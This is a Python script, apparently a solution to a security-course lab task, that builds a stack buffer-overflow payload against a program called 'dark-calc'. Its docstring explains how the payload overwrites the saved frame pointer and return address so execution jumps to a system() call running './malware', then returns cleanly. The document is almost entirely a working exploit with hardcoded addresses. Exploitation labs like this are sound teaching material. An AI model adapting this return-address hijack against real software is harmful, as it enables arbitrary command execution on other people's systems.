#!/usr/bin/env python3
"""Task 1: build the payload for attack/dark-calc.

Idea:
  input() has a 16-byte buffer at [rbp-0x10], followed by saved rbp
  (8 bytes) and saved rip (8 bytes).  gets() gives us an unbounded write.

  input() first does strcpy(command_buf, expression), so the bytes of our
  input are already in the global command_buf.  eval() normally wraps it in
  `echo $((...))`, but we return directly into eval's `system(command_buf)`
  call site (0x401a6b), skipping that wrapping.

  The command is "./malware" followed by an explicit NUL so strcpy stops
  there and command_buf is exactly "./malware" (the binary lives in attack/).

  Saved rbp is set to 0x721000800ff0 (main's rbp on dark-calc's fixed stack),
  so that when eval()'s epilogue executes `leave; ret` after system() and
  fflush(), the return goes back into __wrap_main (0x401c1f), which restores
  the original rsp and lets the process exit cleanly instead of crashing.
"""
import struct
import sys

# Address of `mov edi, 0x6030d0; call system@plt` inside eval().
SYSTEM_CALL_SITE = 0x401A6B
MAIN_RBP = 0x721000800FF0

cmd = b"./malware\x00"
padding = b"A" * (16 - len(cmd))
saved_rbp = struct.pack("<Q", MAIN_RBP)
saved_rip = struct.pack("<Q", SYSTEM_CALL_SITE)
payload = cmd + padding + saved_rbp + saved_rip + b"\n"

sys.stdout.buffer.write(payload)
